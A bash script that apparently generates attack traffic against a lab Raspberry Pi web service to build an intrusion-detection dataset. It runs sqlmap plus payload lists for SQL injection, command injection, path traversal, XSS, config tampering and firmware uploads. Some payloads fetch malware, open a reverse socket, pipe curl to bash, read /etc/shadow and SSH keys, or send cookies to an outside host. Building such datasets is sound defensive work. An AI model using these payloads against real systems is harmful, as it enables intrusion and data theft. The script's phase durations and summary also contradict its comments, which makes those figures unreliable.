#!/bin/bash
# =============================================================
# Web Attack Chain - TOP-UP (per-class durations to reach ~30k, 10 min breaks)
# VM3 (192.168.1.170) -> RPi (192.168.1.215)
# Phase 1 (Gobuster/Nikto) removed: not a dataset class.
# FileUpload is collected separately on VM2.
# 7 classes x 90min + 6 x 10min breaks  ~= 11.5 h
# Target ~27,000 rows/class (SQLi observed ~300 rows/min).
# Per-phase start/end are logged so rows split cleanly by timestamp.
# =============================================================

TARGET="192.168.1.215"
FLASK_PORT="5000"
OUTDIR="/root/iot_attacks/web_topup"
LOGFILE="$OUTDIR/web_topup.log"
TERMLOG="$OUTDIR/terminal.log"
mkdir -p "$OUTDIR"

exec > >(tee -a "$TERMLOG") 2>&1

log() {
    echo "[$(date '+%Y-%m-%dT%H:%M:%S')] $1" | tee -a "$LOGFILE"
}

break_phase() {
    log ">>> 10 minute break (clean phase separation) <<<"
    sleep 600
}

log "===== WEB ATTACK CHAIN TOP-UP START ====="
log "Target: $TARGET:$FLASK_PORT"
SCRIPT_START=$(date +%s)


# =============================================================
# PHASE 2: SQL injection - 310 min
# Loop sqlmap + manual payloads against /api/login and /api/search
# Estimated: ~35 rows/min x 180 min = ~6,300 rows
# =============================================================
log "--- PHASE 2: SQL injection (90 min) ---"
PHASE2_START=$(date +%s)
PHASE2_END=$((PHASE2_START + 18600))

ITER=0
while [ $(date +%s) -lt $PHASE2_END ]; do
    ITER=$((ITER + 1))
    log "Phase 2 iteration #$ITER"

    # SQLmap against login endpoint
    sqlmap -u "http://$TARGET:$FLASK_PORT/api/login" \
        --data="username=admin&password=test" \
        --method=POST \
        --level=2 \
        --risk=2 \
        --batch \
        --random-agent \
        --output-dir="$OUTDIR/sqlmap_$ITER" \
        2>>"$LOGFILE" || true

    sleep 2

    # Manual SQL injection payloads against search
    for PAYLOAD in \
        "' OR '1'='1" \
        "' OR 1=1--" \
        "admin'--" \
        "' UNION SELECT NULL--" \
        "1; DROP TABLE users--" \
        "' OR 'x'='x" \
        "') OR ('1'='1" \
        "' AND 1=1--" \
        "' AND SLEEP(2)--" \
        "1' ORDER BY 1--"; do
        curl -s -G \
            "http://$TARGET:$FLASK_PORT/api/search" \
            --data-urlencode "q=$PAYLOAD" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE2_DONE=$(date +%s)
log "Phase 2 done — $ITER iterations in $((PHASE2_DONE - PHASE2_START))s"
break_phase

# =============================================================
# PHASE 3: Command injection - 260 min
# Loop payloads against /api/command endpoint
# Estimated: ~40 rows/min x 180 min = ~7,200 rows
# =============================================================
log "--- PHASE 3: Command injection (90 min) ---"
PHASE3_START=$(date +%s)
PHASE3_END=$((PHASE3_START + 15600))

ITER=0
while [ $(date +%s) -lt $PHASE3_END ]; do
    ITER=$((ITER + 1))
    log "Phase 3 iteration #$ITER"

    for PAYLOAD in \
        "; ls -la" \
        "| cat /etc/passwd" \
        "; whoami" \
        "& id" \
        "; uname -a" \
        "| netstat -an" \
        "; ps aux" \
        "$(id)" \
        "; cat /proc/version" \
        "| wget http://192.168.1.156/malware -O /tmp/m" \
        "; curl http://192.168.1.156:8080/cmd" \
        "| python3 -c 'import socket; s=socket.socket(); s.connect((\"192.168.1.156\",4444))'" \
        "; rm -rf /tmp/*" \
        "| dd if=/dev/urandom of=/tmp/test bs=1M count=1"; do

        curl -s -X POST \
            "http://$TARGET:$FLASK_PORT/api/command" \
            -H "Content-Type: application/json" \
            -d "{\"command\":\"ping $PAYLOAD\"}" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE3_DONE=$(date +%s)
log "Phase 3 done — $ITER iterations in $((PHASE3_DONE - PHASE3_START))s"
break_phase

# =============================================================
# PHASE 4: Directory traversal - 315 min
# Loop path traversal payloads against /api/files endpoint
# Estimated: ~38 rows/min x 180 min = ~6,840 rows
# =============================================================
log "--- PHASE 4: Directory traversal (90 min) ---"
PHASE4_START=$(date +%s)
PHASE4_END=$((PHASE4_START + 18900))

ITER=0
while [ $(date +%s) -lt $PHASE4_END ]; do
    ITER=$((ITER + 1))
    log "Phase 4 iteration #$ITER"

    for PAYLOAD in \
        "../../../etc/passwd" \
        "../../etc/shadow" \
        "../../../etc/hosts" \
        "....//....//....//etc/passwd" \
        "%2e%2e%2f%2e%2e%2fetc%2fpasswd" \
        "..%2F..%2Fetc%2Fpasswd" \
        "/etc/passwd" \
        "../../proc/self/environ" \
        "../../../var/log/syslog" \
        "../../home/pi/.ssh/id_rsa" \
        "..%252f..%252fetc%252fpasswd" \
        "%252e%252e%252fetc%252fpasswd" \
        "....\/....\/etc/passwd" \
        "../../../root/.bash_history"; do

        curl -s -G \
            "http://$TARGET:$FLASK_PORT/api/files" \
            --data-urlencode "name=$PAYLOAD" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE4_DONE=$(date +%s)
log "Phase 4 done — $ITER iterations in $((PHASE4_DONE - PHASE4_START))s"
break_phase

# =============================================================
# PHASE 5: XSS probing - 250 min
# Loop XSS payloads against /api/search endpoint
# Estimated: ~26 rows/min x 240 min = ~6,240 rows
# =============================================================
log "--- PHASE 5: XSS probing (90 min) ---"
PHASE5_START=$(date +%s)
PHASE5_END=$((PHASE5_START + 15000))

ITER=0
while [ $(date +%s) -lt $PHASE5_END ]; do
    ITER=$((ITER + 1))
    log "Phase 5 iteration #$ITER"

    for PAYLOAD in \
        "<script>alert(1)</script>" \
        "<img src=x onerror=alert(1)>" \
        "javascript:alert(document.cookie)" \
        "<svg onload=alert(1)>" \
        "'><script>alert(1)</script>" \
        "<body onload=alert(1)>" \
        "<iframe src=javascript:alert(1)>" \
        "\"><img src=x onerror=alert(1)>" \
        "<script>document.location='http://192.168.1.156/?c='+document.cookie</script>" \
        "<script>fetch('http://192.168.1.156/steal?c='+document.cookie)</script>" \
        "<input onfocus=alert(1) autofocus>" \
        "<details open ontoggle=alert(1)>" \
        "';alert(1)//" \
        "<math><mtext></table><img src=x onerror=alert(1)>"; do

        curl -s -G \
            "http://$TARGET:$FLASK_PORT/api/search" \
            --data-urlencode "q=$PAYLOAD" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE5_DONE=$(date +%s)
log "Phase 5 done — $ITER iterations in $((PHASE5_DONE - PHASE5_START))s"
break_phase

# =============================================================
# PHASE 6: Config tampering - 120 min
# Aggressive loop against /api/config endpoint
# GET + POST with malicious config values
# =============================================================
log "--- PHASE 6: Config tampering (90 min) ---"
PHASE6_START=$(date +%s)
PHASE6_END=$((PHASE6_START + 7200))

ITER=0
while [ $(date +%s) -lt $PHASE6_END ]; do
    ITER=$((ITER + 1))

    # Read current config
    curl -s -X GET \
        "http://$TARGET:$FLASK_PORT/api/config" \
        -o /dev/null 2>/dev/null

    # Tamper with config values
    for PAYLOAD in \
        '{"admin_enabled":true,"debug":true,"log_level":"off"}' \
        '{"secret_key":"hacked","jwt_secret":"pwned"}' \
        '{"db_host":"192.168.1.156","db_port":3306}' \
        '{"allowed_ips":["0.0.0.0/0"],"auth_required":false}' \
        '{"firmware_url":"http://192.168.1.156/malware.bin"}' \
        '{"max_connections":99999,"rate_limit":0}' \
        '{"backup_enabled":false,"encryption":false}' \
        '{"remote_access":true,"ssh_port":22}'; do

        curl -s -X POST \
            "http://$TARGET:$FLASK_PORT/api/config" \
            -H "Content-Type: application/json" \
            -d "$PAYLOAD" \
            -o /dev/null 2>/dev/null
        sleep 0.3
    done

    sleep 1
done

PHASE6_DONE=$(date +%s)
log "Phase 6 done — $ITER iterations in $((PHASE6_DONE - PHASE6_START))s"
break_phase

# =============================================================
# PHASE 7: Firmware attack - 210 min
# Aggressive loop against /api/firmware endpoint
# Upload malicious firmware payloads
# =============================================================
log "--- PHASE 7: Firmware attack (90 min) ---"
PHASE7_START=$(date +%s)
PHASE7_END=$((PHASE7_START + 12600))

# Create fake malicious firmware files
dd if=/dev/urandom of="$OUTDIR/fake_firmware.bin" bs=1K count=100 2>/dev/null
echo '#!/bin/bash\ncurl http://192.168.1.156/shell.sh | bash' > "$OUTDIR/malware.sh"
echo '<firmware><version>9.9.9</version><payload>AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA</payload></firmware>' > "$OUTDIR/fake_firmware.xml"

ITER=0
while [ $(date +%s) -lt $PHASE7_END ]; do
    ITER=$((ITER + 1))

    # Upload binary firmware
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -F "firmware=@$OUTDIR/fake_firmware.bin" \
        -F "version=9.9.9" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Upload script as firmware
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -F "firmware=@$OUTDIR/malware.sh" \
        -F "version=1.0.0-pwned" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Upload XML firmware
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -F "firmware=@$OUTDIR/fake_firmware.xml" \
        -F "version=evil" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # JSON firmware update request
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -H "Content-Type: application/json" \
        -d '{"url":"http://192.168.1.156/malware.bin","version":"9.9.9","force":true}' \
        -o /dev/null 2>/dev/null
    sleep 0.3

    sleep 1
done

PHASE7_DONE=$(date +%s)
log "Phase 7 done — $ITER iterations in $((PHASE7_DONE - PHASE7_START))s"
break_phase

# =============================================================
# PHASE 8: User enumeration + info disclosure - 75 min
# Aggressive loop against /api/users, /api/debug, /api/login
# =============================================================
log "--- PHASE 8: User enumeration + info disclosure (90 min) ---"
PHASE8_START=$(date +%s)
PHASE8_END=$((PHASE8_START + 4500))

ITER=0
while [ $(date +%s) -lt $PHASE8_END ]; do
    ITER=$((ITER + 1))

    # User enumeration
    curl -s -X GET \
        "http://$TARGET:$FLASK_PORT/api/users" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Info disclosure via debug endpoint
    curl -s -X GET \
        "http://$TARGET:$FLASK_PORT/api/debug" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Username enumeration via login timing
    for USER in admin root pi user guest administrator test service backup; do
        curl -s -X POST \
            "http://$TARGET:$FLASK_PORT/api/login" \
            -H "Content-Type: application/json" \
            -d "{\"username\":\"$USER\",\"password\":\"wrongpassword\"}" \
            -o /dev/null 2>/dev/null
        sleep 0.2
    done

    # Try common admin paths for info disclosure
    for PATH_PROBE in /api/admin /api/status /api/health /api/version /api/env /api/logs; do
        curl -s -X GET \
            "http://$TARGET:$FLASK_PORT$PATH_PROBE" \
            -o /dev/null 2>/dev/null
        sleep 0.2
    done

    sleep 1
done

PHASE8_DONE=$(date +%s)
log "Phase 8 done — $ITER iterations in $((PHASE8_DONE - PHASE8_START))s"

# =============================================================
# SUMMARY
# =============================================================
TOTAL_END=$(date +%s)
TOTAL=$((TOTAL_END - SCRIPT_START))
HOURS=$((TOTAL / 3600))
MINS=$(( (TOTAL % 3600) / 60 ))

log "===== WEB ATTACK CHAIN 1-DAY RUN COMPLETE ====="
log "Total runtime: ${TOTAL}s (~${HOURS}h ${MINS}m)"
log ""
log "Estimated row counts (check RPi extractor):"
log "  Phase 1 (Gobuster+Nikto):  ~1,140 rows → device_170_*.csv"
log "  Phase 2 (SQL injection):   ~6,300 rows → device_170_*.csv"
log "  Phase 3 (Cmd injection):   ~7,200 rows → device_170_*.csv"
log "  Phase 4 (Dir traversal):   ~6,840 rows → device_170_*.csv"
log "  Phase 5 (XSS):             ~6,240 rows → device_170_*.csv"
log "  Phase 6 (Config tamper):   TBD         → device_170_*.csv"
log "  Phase 7 (Firmware):        TBD         → device_170_*.csv"
log "  Phase 8 (User enum):       TBD         → device_170_*.csv"
log ""
log "Run count_phases.py on RPi to verify actual counts."
